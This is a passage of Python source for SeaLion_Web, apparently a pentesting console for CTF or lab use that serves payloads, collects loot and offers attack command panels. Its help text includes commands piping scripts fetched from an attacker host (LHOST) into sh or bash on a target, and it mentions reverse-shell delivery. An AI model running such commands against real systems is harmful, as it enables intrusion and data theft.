.sr-name{font-size:13px;font-weight:600;color:var(--accent)}
.sr-ctx{font-size:11px;color:var(--text2);white-space:nowrap;overflow:hidden;
text-overflow:ellipsis}
.sr-empty{padding:16px;text-align:center;color:var(--text2);font-size:13px}
mark{background:rgba(63,185,80,.25);color:inherit;border-bottom:2px solid var(--accent);
padding:0 1px;border-radius:2px}
.search-hl{background:rgba(63,185,80,.25);border-bottom:2px solid var(--accent);
padding:0 1px;border-radius:2px;scroll-margin-top:80px}

/* Search results page */
.search-page-item{background:var(--surface);border:1px solid var(--border);
border-radius:6px;padding:14px 18px;margin:8px 0;transition:border-color .15s}
.search-page-item:hover{border-color:var(--accent)}
.search-page-item a{text-decoration:none}
.search-page-item .sp-header{display:flex;align-items:center;gap:10px;margin-bottom:4px}
.search-page-item .sp-tag{font-size:10px;text-transform:uppercase;letter-spacing:.5px;
padding:2px 8px;border-radius:3px;font-weight:600}
.search-page-item .sp-tag.notes{background:rgba(63,185,80,.15);color:var(--accent)}
.search-page-item .sp-tag.vuln{background:rgba(248,81,73,.15);color:var(--red)}
.search-page-item .sp-tag.tools{background:rgba(63,185,80,.15);color:var(--green)}
.search-page-item .sp-name{font-size:15px;font-weight:600;color:var(--accent)}
.search-page-item .sp-ctx{font-size:12px;color:var(--text2);margin-top:4px;
line-height:1.5}

/* Logs */
.log-table-wrap{max-height:65vh;overflow-y:auto;border:1px solid var(--border);
border-radius:6px;background:var(--bg)}

/* Delivery */
.delivery-card{background:var(--surface);border:1px solid var(--border);border-radius:6px;
padding:16px 20px;margin:10px 0;transition:border-color .15s}
.delivery-card:hover{border-color:var(--accent)}
.dc-header{display:flex;align-items:center;gap:10px;margin-bottom:6px}
.dc-endpoint{background:rgba(63,185,80,.15);color:var(--accent);font-weight:700;
padding:2px 10px;border-radius:3px;font-family:'JetBrains Mono',monospace;font-size:14px}
.dc-title{font-weight:600;color:var(--text);font-size:15px}
.dc-desc{color:var(--text2);font-size:13px;margin-bottom:8px}
.dc-cmd{background:var(--bg);border:1px solid var(--border);border-radius:4px;
padding:8px 12px;font-size:13px;font-family:'JetBrains Mono',monospace;margin-bottom:6px;
overflow-x:auto}
.dc-cmd code{color:var(--green)}
.dc-prereq{font-size:11px;color:var(--text2)}
.dc-prereq code{color:var(--yellow);font-size:11px}
.dc-os-toggle{margin-left:auto;display:inline-flex;border:1px solid var(--border);
border-radius:12px;overflow:hidden;flex-shrink:0;align-self:flex-start}
.dc-os-toggle button{background:var(--surface);border:none;color:var(--text2);
font-size:10px;padding:2px 10px;cursor:pointer;font-family:inherit;letter-spacing:.5px}
.dc-os-toggle button:hover{color:var(--accent)}
.dc-os-toggle button.active{background:var(--accent);color:var(--bg);font-weight:700}
.dc-os-toggle img.os-icon,.fcmd-os img.os-icon{width:14px;height:14px;vertical-align:-2px;margin-right:3px}
.fcmd-os img.os-icon{filter:brightness(0) invert(75%)}
.dc-os-toggle img.os-icon{width:16px;height:16px;margin-right:0;filter:brightness(0) invert(75%)}
.dc-os-toggle button.active img.os-icon{filter:brightness(0)}
.dc-win-note{color:var(--text2);font-size:12px;background:var(--bg);
border:1px dashed var(--border);border-radius:4px;padding:8px 12px;margin-bottom:6px}
.dc-fname{font-weight:600;color:var(--accent)}
.dc-fsize{color:var(--text2);white-space:nowrap}
.dc-fcmd code{color:var(--green);font-size:12px}
.log-table{width:100%;border-collapse:collapse;font-size:13px;font-family:'JetBrains Mono',monospace}
.log-table thead{position:sticky;top:0;background:var(--surface);z-index:1}
.log-table th{text-align:left;padding:8px 12px;font-weight:600;color:var(--text2);
border-bottom:1px solid var(--border);font-size:11px;text-transform:uppercase;letter-spacing:.5px}
.log-table td{padding:6px 12px;border-bottom:1px solid rgba(110,118,129,.15);
vertical-align:top;word-break:break-all}
.log-ts{color:var(--text2);font-size:12px;white-space:nowrap}
.log-client{color:var(--accent);font-weight:600;white-space:nowrap}
.log-msg{color:var(--text)}
.log-table tbody tr:hover{background:var(--hover)}

/* ===== MOBILE RESPONSIVE ===== */
@media(max-width:768px){
  body{font-size:13px}
  .topbar{padding:8px 12px;flex-wrap:wrap;gap:8px}
  .topbar-left{gap:10px;flex-wrap:wrap;width:100%}
  .topbar .logo{font-size:14px}
  .topbar nav{gap:0;flex-wrap:wrap}
  .topbar nav>a,.nav-drop>.nav-drop-btn{font-size:12px;padding:6px 10px}
  .home-layout{display:flex;flex-direction:column;min-height:auto}
  .main-area{order:1;padding:16px;min-height:calc(100dvh - 92px)}
  .sidebar{order:2;border-right:none;border-top:1px solid var(--border);border-bottom:none;padding:12px 16px}
  .seal-container{min-height:0}
  .seal-scene{flex-direction:column;align-items:center}
  .seal-art{font-size:clamp(7.5px,2.35vw,9.7px);line-height:1.1;align-self:center}
  .seal-bubble-wrap{padding-top:8px;width:100%}
  .seal-bubble{margin-left:0;max-width:100%;font-size:12px}
  .seal-bubble::before{display:none}
  .terminal-input{padding-top:12px}
  .terminal-input .prompt-line{font-size:12px}
  .terminal-input input{font-size:14px;min-height:36px}
  .suggestions .sug{padding:12px 14px;min-height:44px}
  .container{padding:16px 12px 60px}
  .page-title{font-size:18px}
  .item-list li a{padding:14px 12px;flex-direction:column;gap:4px}
  .item-list li a .item-desc{font-size:11px}
  .md-content{font-size:13px}
  .md-content h1{font-size:20px}
  .md-content h2{font-size:17px}
  .md-content h3{font-size:14px}
  .md-content pre{padding:10px;font-size:11px}
  .md-content code{font-size:11px}
  .md-content th,.md-content td{padding:6px 8px;font-size:11px}
  .file-card{flex-direction:column;align-items:flex-start;gap:8px;padding:12px}
  .file-card .actions{margin-left:0;width:100%}
  .file-card .actions .btn{flex:1;justify-content:center;padding:8px 12px}
  .file-card .fsize{margin:0}
  .btn{padding:8px 14px;font-size:13px;min-height:40px}
  .btn-group{gap:6px}
  .modal{padding:16px;width:95%}
  .modal textarea{min-height:140px}
  .editor-wrap textarea{min-height:250px;font-size:12px}
  .editor-topbar{flex-direction:column;align-items:flex-start;gap:8px}
  .editor-topbar .fname{font-size:14px}
  .breadcrumb{font-size:11px}
  .search-box input{width:100%;font-size:14px;padding:8px 12px}
  .topbar-right{width:100%;order:3}
  .search-box{width:100%}
  .search-results{width:100%;left:0;right:0}
  .search-page-item{padding:12px}
  .search-page-item .sp-name{font-size:14px}
}
@media(max-width:400px){
  .topbar nav>a,.nav-drop>.nav-drop-btn{font-size:11px;padding:5px 7px}
  .seal-art{font-size:clamp(8.2px,2.68vw,10px)}
  .container{padding:12px 8px 40px}
}
"""

# Asset JS/CSS serviti prima in locale (assets/vendor) con fallback automatico
# sulla CDN: SLWeb funziona anche offline / sotto VPN senza Internet.
_JS_MARKED = "/assets/vendor/marked.min.js"
_JS_MARKED_CDN = "https://cdn.jsdelivr.net/npm/marked@15/marked.min.js"
_JS_HLJS = "/assets/vendor/hljs.min.js"
_JS_HLJS_CDN = "https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.9.0/highlight.min.js"
_CSS_HLJS = "/assets/vendor/hljs-github-dark.min.css"
_CSS_HLJS_CDN = "https://cdn.jsdelivr.net/npm/highlight.js@11/styles/github-dark.min.css"


def _load_tips() -> list[str]:
    if TIPS_FILE.exists():
        return [l for l in TIPS_FILE.read_text(encoding="utf-8", errors="replace").splitlines() if l.strip()]
    return ["SeaLion Console"]


def _trim_ascii_frame(content: str) -> str:
    """Remove blank padding rows without changing the art indentation."""
    lines = content.splitlines()
    while lines and not lines[0].strip():
        lines.pop(0)
    while lines and not lines[-1].strip():
        lines.pop()
    return "\n".join(lines)


def _load_seal_art() -> str:
    if SEALSAY_FILE.exists():
        return _trim_ascii_frame(SEALSAY_FILE.read_text(encoding="utf-8", errors="replace"))
    return ""


def _load_wag_frames() -> list[str]:
    base = _load_seal_art()
    names = ["SL-2", "SL-1", "SL0", "SL1", "SL2"]
    frames = []
    for n in names:
        fp = PROJECT_ROOT / "assets" / f"{n}.txt"
        if fp.exists():
            frames.append(_trim_ascii_frame(fp.read_text(encoding="utf-8", errors="replace")))
        else:
            frames.append(base)
    return frames


def _load_bark_frames() -> list[str]:
    frames = []
    for n in ["SLmouth1", "SLmouth2"]:
        fp = PROJECT_ROOT / "assets" / f"{n}.txt"
        if fp.exists():
            frames.append(_trim_ascii_frame(fp.read_text(encoding="utf-8", errors="replace")))
        else:
            frames.append(_load_seal_art())
    return frames


def _parse_fish_art() -> list[str]:
    fp = PROJECT_ROOT / "assets" / "fish.txt"
    if not fp.exists():
        return []
    content = fp.read_text(encoding="utf-8", errors="replace")
    chunks = re.split(r"^.*\+\d+%\s*food.*$", content, flags=re.MULTILINE)
    arts = []
    for chunk in chunks:
        art = chunk.strip()
        if art and len(art) > 2:
            arts.append(art)
    return arts


def _find_md(root: Path, name: str) -> str | None:
    """Pagina corrispondente a un indirizzo scritto con .md, con maiuscole
    diverse o relativo a un'altra nota (AD/README/ad-basics.md)."""
    keys = {str(p.relative_to(root).with_suffix("")).lower():
            str(p.relative_to(root).with_suffix("")) for p in root.rglob("*.md")}
    wanted = re.sub(r"\.md$", "", name.strip("/"), flags=re.I).lower()
    parent, _, last = wanted.rpartition("/")
    sibling = f"{parent.rpartition('/')[0]}/{last}".strip("/") if parent in keys else ""
    return keys.get(wanted) or keys.get(sibling)


def _discover_notes() -> list[tuple[str, str]]:
    if not NOTES_ROOT.is_dir():
        return []
    acronyms = {"ctf": "CTF", "ssh": "SSH"}
    out = []
    for p in NOTES_ROOT.rglob("*.md"):
        key = str(p.relative_to(NOTES_ROOT).with_suffix(""))
        stem = p.stem
        title = ""
        try:
            for line in p.read_text(encoding="utf-8", errors="replace").splitlines():
                if line.startswith("# "):
                    title = line[2:].strip()
                    break
        except OSError:
            pass
        if not title:
            title = acronyms.get(stem.lower(), stem.replace("-", " ").title())
        out.append((key, title))
    return sorted(out)


def _discover_vulns() -> list[tuple[str, str]]:
    if not VULN_ROOT.is_dir():
        return []
    return sorted((p.stem, p.stem.upper()) for p in VULN_ROOT.glob("*.md"))


def _discover_tools() -> list[tuple[str, str]]:
    if not TOOL_ROOT.is_dir():
        return []
    results = []
    for p in sorted(TOOL_ROOT.iterdir(), key=lambda x: x.name.lower()):
        if p.is_dir() and not p.name.startswith(".") and not p.name.startswith("__"):
            help_f = p / "help.md"
            if not help_f.exists():
                help_f = p / "help.txt"
            if help_f.exists():
                results.append((p.name, p.name))
    return results


def _base_html(title: str, body: str, active: str = "") -> str:
    docs_keys = {"notes", "vuln", "tools"}
    server_keys = {"static", "delivery", "loot", "recon", "bloodhound", "logs", "catch"}

    def _drop(label, items, active_key):
        is_active = active_key in {k for _, _, k in items}
        bcls = ' class="nav-drop-btn active"' if is_active else ' class="nav-drop-btn"'
        h = f'<div class="nav-drop"><span{bcls}>{label} ▾</span><div class="nav-drop-menu">'
        for href, lbl, key in items:
            acls = ' class="active"' if key == active_key else ""
            h += f'<a href="{href}"{acls}>{lbl}</a>'
        h += '</div></div>'
        return h

    home_cls = ' class="active"' if active == "home" else ""
    nav_html = f'<a href="/"{home_cls}>Home</a>'
    nav_html += _drop("Docs", [
        ("/notes/", "Notes", "notes"),
        ("/vuln/", "Vuln", "vuln"),
        ("/tools/", "Tools", "tools"),
    ], active)
    nav_html += _drop("Server", [
        ("/static/", "Payload", "static"),
        ("/delivery", "Delivery", "delivery"),
        ("/loot/", "Loot", "loot"),
        ("/recon", "Recon", "recon"),
        ("/bloodhound", "BloodHound", "bloodhound"),
        ("/catch", "Catch", "catch"),
        ("/logs", "Logs", "logs"),
    ], active)
    pet_cls = ' class="active"' if active == "pet" else ""
    nav_html += f'<a href="/pet"{pet_cls}>Pet</a>'
    burp_cls = ' class="active"' if active == "burp" else ""
    nav_html += f'<a href="/burp"{burp_cls}>BURP</a>'
    report_cls = ' class="active"' if active == "report" else ""
    nav_html += f'<a href="/report"{report_cls}>Report</a>'
    st_cls = ' class="active"' if active == "subnettools" else ""
    nav_html += f'<a href="/subnettools"{st_cls}>SubnetTools</a>'

    return f"""<!DOCTYPE html>
<html lang="it"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" type="image/png" href="/assets/favicon.png">
<title>{html.escape(title)} — SeaLion_Web</title>
<link rel="stylesheet" href="{_CSS_HLJS}" onerror="this.onerror=null;this.href='{_CSS_HLJS_CDN}'">
<style>{_CSS}</style>
<style>
#sl-toast{{position:fixed;bottom:28px;left:50%;transform:translateX(-50%);
background:var(--surface);border:1px solid var(--accent);color:var(--accent);
padding:9px 20px;border-radius:6px;font-size:13px;font-family:inherit;
opacity:0;pointer-events:none;transition:opacity .35s ease;z-index:9999;
box-shadow:0 4px 18px rgba(0,0,0,.45)}}
#sl-toast.show{{opacity:1}}
.copy-btn{{background:transparent;border:1px solid var(--border);border-radius:4px;
color:var(--text2);cursor:pointer;font-size:11px;padding:1px 7px;margin-left:6px;
vertical-align:middle;line-height:1.5}}
.copy-btn:hover{{color:var(--accent);border-color:var(--accent)}}
.copyable{{cursor:pointer}}
.copyable:hover code{{color:var(--accent)}}
</style>
<script src="{_JS_MARKED}"></script>
<script>if(typeof marked==='undefined')document.write('<script src="{_JS_MARKED_CDN}"><\\/script>')</script>
<script src="{_JS_HLJS}"></script>
<script>if(typeof hljs==='undefined')document.write('<script src="{_JS_HLJS_CDN}"><\\/script>')</script>
</head><body>
<div class="topbar">
<div class="topbar-left">
<a href="/" class="logo"><img src="/assets/logo.svg" alt="SeaLion" style="height:28px;width:auto;filter:drop-shadow(0 0 6px rgba(63,185,80,.35))"> SeaLion_Web</a>
<nav>{nav_html}</nav>
</div>
<div class="topbar-right">
<span class="version-tag">v{_sl_version_hash()}</span>
<div class="search-box">
<input type="text" id="global-search" placeholder="Cerca..." autocomplete="off" spellcheck="false">
<div class="search-results" id="search-results"></div>
</div>
</div>
</div>
{body}
<script>
(function(){{
  const input=document.getElementById('global-search');
  const box=document.getElementById('search-results');
  let timer=null;
  function doSearch(){{
    const q=input.value.trim();
    if(q.length<2){{box.classList.remove('open');box.innerHTML='';return;}}
    fetch('/api/search?q='+encodeURIComponent(q))
    .then(r=>r.json()).then(data=>{{
      if(!data.results||!data.results.length){{
        box.innerHTML='<div class="sr-empty">Nessun risultato</div>';
        box.classList.add('open');return;
      }}
      const cats={{notes:'Notes',vuln:'Vuln',tools:'Tools'}};
      box.innerHTML=data.results.map(r=>{{
        const href=r.href+'?q='+encodeURIComponent(q);
        return `<a class="sr-item" href="${{href}}">` +
          `<span class="sr-tag">${{cats[r.section]||r.section}}</span>` +
          `<span class="sr-name">${{hl(r.name,q)}}</span>` +
          `<span class="sr-ctx">${{hl(r.context,q)}}</span></a>`;
      }}).join('');
      box.classList.add('open');
    }}).catch(()=>{{box.innerHTML='<div class="sr-empty">Errore</div>';box.classList.add('open');}});
  }}
  function esc(s){{const d=document.createElement('div');d.textContent=s;return d.innerHTML;}}
  function hl(text,q){{
    const e=esc(text),re=new RegExp('('+esc(q).replace(/[.*+?^${{}}()|[\\]\\\\]/g,'\\\\$&')+')','gi');
    return e.replace(re,'<mark>$1</mark>');
  }}
  input.addEventListener('input',()=>{{clearTimeout(timer);timer=setTimeout(doSearch,250);}});
  input.addEventListener('focus',()=>{{if(box.innerHTML)box.classList.add('open');}});
  document.addEventListener('click',e=>{{if(!e.target.closest('.search-box'))box.classList.remove('open');}});
  input.addEventListener('keydown',e=>{{
    if(e.key==='Escape'){{box.classList.remove('open');input.blur();}}
    if(e.key==='Enter'){{
      const first=box.querySelector('.sr-item');
      if(first)location.href=first.href;
      else if(input.value.trim().length>=2)location.href='/search?q='+encodeURIComponent(input.value.trim());
    }}
  }});
}})();
</script>
<script>
// Apri i link esterni in una nuova finestra/tab
document.addEventListener('click',function(e){{
  const a=e.target.closest&&e.target.closest('a[href^="http"]');
  if(!a)return;
  let url;
  try{{url=new URL(a.href);}}catch(_){{return;}}
  if(url.host===location.host)return;
  e.preventDefault();
  window.open(a.href,'_blank','noopener');
}});
// Marca comunque i link esterni gia presenti nel DOM
document.querySelectorAll('a[href^="http"]').forEach(a=>{{
  try{{if(new URL(a.href).host!==location.host){{a.target='_blank';a.rel='noopener';}}}}catch(_){{}}
}});
</script>
<div id="sl-toast"></div>
<script>
(function(){{
  var toastTimer=null;
  window.slToast=function(msg){{
    var t=document.getElementById('sl-toast');
    if(!t)return;
    t.textContent=msg||'Copiato!';
    t.classList.add('show');
    clearTimeout(toastTimer);
    toastTimer=setTimeout(function(){{t.classList.remove('show');}},1600);
  }};
  window.slCopy=function(text,msg){{
    function done(){{slToast(msg||'Comando copiato negli appunti ✔');}}
    if(navigator.clipboard&&navigator.clipboard.writeText){{
      navigator.clipboard.writeText(text).then(done).catch(function(){{fallback();}});
    }}else{{fallback();}}
    function fallback(){{
      var ta=document.createElement('textarea');
      ta.value=text;ta.style.position='fixed';ta.style.opacity='0';
      document.body.appendChild(ta);ta.select();
      try{{document.execCommand('copy');done();}}catch(e){{slToast('Copia non riuscita');}}
      document.body.removeChild(ta);
    }}
  }};
  // delega globale: qualunque elemento con data-copy copia al click
  document.addEventListener('click',function(e){{
    var el=e.target.closest('[data-copy]');
    if(!el)return;
    e.preventDefault();
    slCopy(el.getAttribute('data-copy'),el.getAttribute('data-copy-msg'));
  }});
}})();
</script>
</body></html>"""


def _page_home() -> str:
    tips = _load_tips()
    tip = random.choice(tips)
    seal = html.escape(_load_seal_art())

    wag_frames = _load_wag_frames()
    wag_json = json.dumps(wag_frames)
    bark_frames = _load_bark_frames()
    bark1_json = json.dumps(bark_frames[0])
    bark2_json = json.dumps(bark_frames[1])

    n_notes = len(_discover_notes())
    n_vulns = len(_discover_vulns())
    n_tools = len(_discover_tools())
    n_static = len([f for f in STATIC_ROOT.iterdir() if f.is_file() and not f.name.startswith(".")]) if STATIC_ROOT.is_dir() else 0
    n_loot = len(_discover_loot())
    n_recon = _count_recon_scans()

    body = f"""
<div class="home-layout">
<div class="sidebar">
  <div class="info-box home-meta">
    <div class="label">Versione:</div>
    <div class="value">v{_sl_version_hash()}</div>
  </div>
  <div class="info-box home-meta">
    <div class="label">GitHub:</div>
    <a href="https://github.com/Starlix27/SeaLion_Console">github.com/Starlix27/SeaLion_Console</a>
  </div>
  <div class="info-box home-meta">
    <div class="label">Creatrice:</div>
    <a href="https://github.com/Starlix27">@Starlix27</a>
  </div>
  <div class="info-box home-nav home-docs">
    <div class="label">Docs:</div>
    <ul class="cat-list">
      <li><a href="/notes/">Notes</a><span class="cnt">{n_notes} guide</span></li>
      <li><a href="/vuln/">Vuln</a><span class="cnt">{n_vulns} protocolli</span></li>
      <li><a href="/tools/">Tools</a><span class="cnt">{n_tools} tool</span></li>
    </ul>
  </div>
  <div class="info-box home-nav home-server">
    <div class="label">Server:</div>
    <ul class="cat-list">
      <li><a href="/static/">Payload</a><span class="cnt">{n_static} file</span></li>
      <li><a href="/delivery">Delivery</a><span class="cnt">payload &amp; curl</span></li>
      <li><a href="/loot/">Loot</a><span class="cnt">{n_loot} file</span></li>
      <li><a href="/recon">Recon</a><span class="cnt">{n_recon} scan</span></li>
      <li><a href="/bloodhound">BloodHound</a><span class="cnt">grafi AD</span></li>
      <li><a href="/catch">Catch</a><span class="cnt">OOB listeners</span></li>
      <li><a href="/logs">Logs</a><span class="cnt">server logs</span></li>
    </ul>
  </div>
  <div class="info-box home-nav home-tools">
    <div class="label">Strumenti:</div>
    <ul class="cat-list">
      <li><a href="/pet">Pet</a><span class="cnt">sealion virtuale</span></li>
      <li><a href="/burp">BURP</a><span class="cnt">password profiler</span></li>
      <li><a href="/report">Report</a><span class="cnt">report di pentest</span></li>
      <li><a href="/tools/ivre/" id="ivre-link">IVRE</a><span class="cnt" id="ivre-cnt">shodan self-hosted</span></li>
    </ul>
  </div>
  <div class="info-box home-pet" id="pet-widget" style="display:none">
    <div class="label">SeaLion Pet:</div>
    <div id="pet-home-name" class="value" style="cursor:pointer;color:var(--accent)" title="Apri Pet Portal"></div>
    <div id="pet-home-bars" style="margin-top:6px"></div>
  </div>
</div>
<div class="main-area">
  <div class="seal-container">
    <div class="seal-scene">
      <pre class="seal-art">{seal}</pre>
      <div class="seal-bubble-wrap">
        <div class="seal-bubble">{html.escape(tip)}</div>
      </div>
    </div>
  </div>
  <div class="terminal-input">
    <div id="term-output"></div>
    <div class="suggestions" id="suggestions"></div>
    <div class="prompt-line">
      <span class="user">user@slweb</span>:<span class="path">~</span>$&nbsp;
      <input type="text" id="term-input" placeholder="help, notes, vuln, tools, payload..." autocomplete="off" spellcheck="false">
    </div>
  </div>
</div>
</div>
<script>
(function(){{
  const cats=[
    {{name:'notes',label:'Notes',cnt:'{n_notes} guide',href:'/notes/'}},
    {{name:'vuln',label:'Vuln',cnt:'{n_vulns} protocolli',href:'/vuln/'}},
    {{name:'tools',label:'Tools',cnt:'{n_tools} tool',href:'/tools/'}},
    {{name:'static',label:'Payload',cnt:'{n_static} file',href:'/static/'}},
    {{name:'payload',label:'Payload',cnt:'{n_static} file',href:'/static/'}},
    {{name:'loot',label:'Loot',cnt:'{n_loot} file',href:'/loot/'}},
    {{name:'recon',label:'Recon',cnt:'{n_recon} scan',href:'/recon'}},
    {{name:'bloodhound',label:'BloodHound',cnt:'grafi AD',href:'/bloodhound'}},
    {{name:'delivery',label:'Delivery',cnt:'payload & curl',href:'/delivery'}},
    {{name:'catch',label:'Catch',cnt:'OOB listeners',href:'/catch'}},
    {{name:'logs',label:'Logs',cnt:'server logs',href:'/logs'}},
    {{name:'pet',label:'Pet',cnt:'sealion virtuale',href:'/pet'}},
    {{name:'minigame',label:'Minigame',cnt:'quiz pentesting',href:'/pet/minigame'}},
    {{name:'burp',label:'BURP',cnt:'password profiler',href:'/burp'}},
    {{name:'report',label:'Report',cnt:'report di pentest',href:'/report'}},
    {{name:'ivre',label:'IVRE',cnt:'shodan self-hosted',href:'/tools/ivre/'}},
  ];
  const input=document.getElementById('term-input');
  const box=document.getElementById('suggestions');
  const out=document.getElementById('term-output');
  let sel=-1;
  const hist=[];let hpos=-1;

  const HELP=
    '<span class="t-head">SeaLion Web — Comandi disponibili</span>\\n\\n'+
    '  <span class="t-section">— Docs</span>\\n'+
    '  <span class="t-accent">notes</span>       <span class="t-line">Apri le guide di pentesting ({n_notes} disponibili)</span>\\n'+
    '              <span class="t-line">Argomenti: footprinting, shells, password cracking, SSH, ecc.</span>\\n'+
    '  <span class="t-accent">vuln</span>        <span class="t-line">Apri le cheatsheet per protocollo ({n_vulns} protocolli)</span>\\n'+
    '              <span class="t-line">Ogni scheda ha: descrizione, porte, vuln comuni, comandi enum</span>\\n'+
    '  <span class="t-accent">tools</span>       <span class="t-line">Documentazione e help dei tool installabili ({n_tools})</span>\\n'+
    '              <span class="t-line">Ogni tool ha guida d\\\'uso, opzioni principali ed esempi</span>\\n\\n'+
    '  <span class="t-section">— Server</span>\\n'+
    '  <span class="t-accent">payload</span>     <span class="t-line">File manager per payload ({n_static} file)</span>\\n'+
    '              <span class="t-line">Crea, importa, modifica e scarica file serviti su /static/</span>\\n'+
    '  <span class="t-accent">delivery</span>    <span class="t-line">Pannello comandi curl per post-exploitation</span>\\n'+
    '              <span class="t-line">Reverse shell, upgrade TTY, upload file — comandi pronti da copiare</span>\\n'+
    '  <span class="t-accent">loot</span>        <span class="t-line">File ricevuti dalla vulnbox ({n_loot} file)</span>\\n'+
    '              <span class="t-line">Visualizza, scarica ed elimina i file caricati via curl /upload</span>\\n'+
    '  <span class="t-accent">recon</span>       <span class="t-line">Scansioni salvate ({n_recon}): risultati per porta, registro, eliminazione</span>\\n'+
    '  <span class="t-accent">bloodhound</span>  <span class="t-line">Grafo dei dati di bloodhound-python: permessi e percorsi verso Domain Admins</span>\\n'+
    '  <span class="t-accent">logs</span>        <span class="t-line">Log delle richieste HTTP ricevute dal server</span>\\n'+
    '  <span class="t-accent">tunnel</span>      <span class="t-line">Port forwarding via chisel per accedere a servizi interni</span>\\n'+
    '              <span class="t-line">Mappa porte del target nel browser locale (tunnel help)</span>\\n\\n'+
    '  <span class="t-section">— Strumenti</span>\\n'+
    '  <span class="t-accent">pet</span>         <span class="t-line">Pet Portal — nutri, gioca e cura il tuo sealion</span>\\n'+
    '              <span class="t-line">Feed, play, annoy + mini-games (blackjack, wordle, 8ball)</span>\\n'+
    '  <span class="t-accent">minigame</span>    <span class="t-line">Quiz fullscreen con 500 domande di pentesting</span>\\n'+
    '  <span class="t-accent">burp</span>        <span class="t-line">BURP — Profiler password avanzato (sostituisce CUPP)</span>\\n'+
    '  <span class="t-accent">report</span>      <span class="t-line">Report di penetration test — crea, anteprima e PDF dal template</span>\\n'+
    '  <span class="t-accent">ivre</span>        <span class="t-line">IVRE — Shodan self-hosted: ricerca a filtri, screenshot, scan import</span>\\n\\n'+
    '  <span class="t-section">— Wordlists</span>\\n'+
    '  <span class="t-accent">wordfind</span>    <span class="t-line">Wizard wordlist — suggerisce liste e comandi per fuzzing/brute-force</span>\\n'+
    '  <span class="t-accent">wordgen</span>     <span class="t-line">Wizard creazione wordlist personalizzate (cewl, crunch, ecc.)</span>\\n'+
    '  <span class="t-accent">passfind</span>    <span class="t-line">Wizard password cracking — hash, file protetti, archivi, servizi</span>\\n\\n'+
    '  <span class="t-section">— Terminale</span>\\n'+
    '  <span class="t-accent">help</span>        <span class="t-line">Mostra questo messaggio</span>\\n'+
    '  <span class="t-accent">help</span> <span class="t-line">&lt;cmd&gt;</span>  <span class="t-line">Dettagli su un comando (es. <span class="t-accent">help loot</span>)</span>\\n'+
    '  <span class="t-accent">version</span>     <span class="t-line">Versione SLConsole</span>\\n'+
    '  <span class="t-accent">clear</span>       <span class="t-line">Pulisci il terminale</span>\\n';

  const CMD_HELP={{
    notes:
      '<span class="t-head">notes — Guide di Pentesting</span>\\n\\n'+
      '<span class="t-line">Apre la sezione con {n_notes} guide scritte su argomenti di pentesting.</span>\\n'+
      '<span class="t-line">Ogni guida copre metodologia, comandi utili e tool consigliati.</span>\\n\\n'+
      '<span class="t-line">Argomenti disponibili: footprinting, info gathering, shells,</span>\\n'+
      '<span class="t-line">password cracking, SSH, Impacket, network services, PowerShell.</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">notes</span> verrai portato alla pagina delle guide.</span>',
    vuln:
      '<span class="t-head">vuln — Cheatsheet Protocolli</span>\\n\\n'+
      '<span class="t-line">Apre la sezione con {n_vulns} cheatsheet, una per protocollo di rete.</span>\\n'+
      '<span class="t-line">Ogni scheda include:</span>\\n'+
      '<span class="t-line">  • Descrizione del servizio e porte standard</span>\\n'+
      '<span class="t-line">  • Vulnerabilità comuni e vettori d\\\'attacco</span>\\n'+
      '<span class="t-line">  • Comandi di enumerazione pronti da usare</span>\\n'+
      '<span class="t-line">  • Tool consigliati per quel protocollo</span>\\n\\n'+
      '<span class="t-line">Protocolli: FTP, SSH, SMTP, SMB, DNS, RDP, MySQL, MSSQL, NFS,</span>\\n'+
      '<span class="t-line">SNMP, IPMI, IMAP/POP3, WinRM, WMI, Oracle TNS.</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">vuln</span> verrai portato alla pagina delle cheatsheet.</span>',
    tools:
      '<span class="t-head">tools — Documentazione Tool</span>\\n\\n'+
      '<span class="t-line">Apre la sezione con {n_tools} tool di sicurezza documentati.</span>\\n'+
      '<span class="t-line">Per ogni tool trovi: descrizione, opzioni principali, esempi d\\\'uso</span>\\n'+
      '<span class="t-line">e casi d\\\'uso comuni durante un engagement.</span>\\n\\n'+
      '<span class="t-line">Categorie: recon, OSINT, fuzzing, enum, brute-force, exploit,</span>\\n'+
      '<span class="t-line">post-exploitation, password cracking, wordlist.</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">tools</span> verrai portato alla pagina dei tool.</span>',
    static:
      '<span class="t-head">payload — File Manager Payload</span>\\n\\n'+
      '<span class="t-line">Apre il file manager per i payload in <code>static/</code>.</span>\\n'+
      '<span class="t-line">Da qui puoi creare, importare, modificare ed eliminare file</span>\\n'+
      '<span class="t-line">che il server serve su <code>/static/&lt;nome&gt;</code>.</span>\\n\\n'+
      '<span class="t-line">I file precaricati includono linseal, linpeas, linenum,</span>\\n'+
      '<span class="t-line">linux-exploit-suggester e pspy.</span>\\n\\n'+
      '<span class="t-line">Il target può scaricarli con:</span>\\n'+
      '<span class="t-accent">  curl http://LHOST:2727/static/linseal.sh | sh</span>\\n'+
      '<span class="t-accent">  curl http://LHOST:2727/static/linpeas.sh | bash</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">static</span> verrai portato al file manager.</span>',
    payload:
      '<span class="t-head">payload — File Manager Payload</span>\\n\\n'+
      '<span class="t-line">Apre il file manager per i payload in <code>static/</code>.</span>\\n'+
      '<span class="t-line">Da qui puoi creare, importare, modificare ed eliminare file</span>\\n'+
      '<span class="t-line">che il server serve su <code>/static/&lt;nome&gt;</code>.</span>\\n\\n'+
      '<span class="t-line">I file precaricati includono linseal, linpeas, linenum,</span>\\n'+
      '<span class="t-line">linux-exploit-suggester e pspy.</span>\\n\\n'+
      '<span class="t-line">Il target può scaricarli con:</span>\\n'+
      '<span class="t-accent">  curl http://LHOST:2727/static/linseal.sh | sh</span>\\n'+
      '<span class="t-accent">  curl http://LHOST:2727/static/linpeas.sh | bash</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">static</span> verrai portato al file manager.</span>',
    loot:
      '<span class="t-head">loot — File dalla Vulnbox</span>\\n\\n'+
      '<span class="t-line">Apre la sezione con i file caricati dalla vulnbox ({n_loot} presenti).</span>\\n'+
      '<span class="t-line">Da qui puoi visualizzare, scaricare ed eliminare ogni file.</span>\\n\\n'+
      '<span class="t-line">Come caricare file dalla macchina vittima:</span>\\n'+
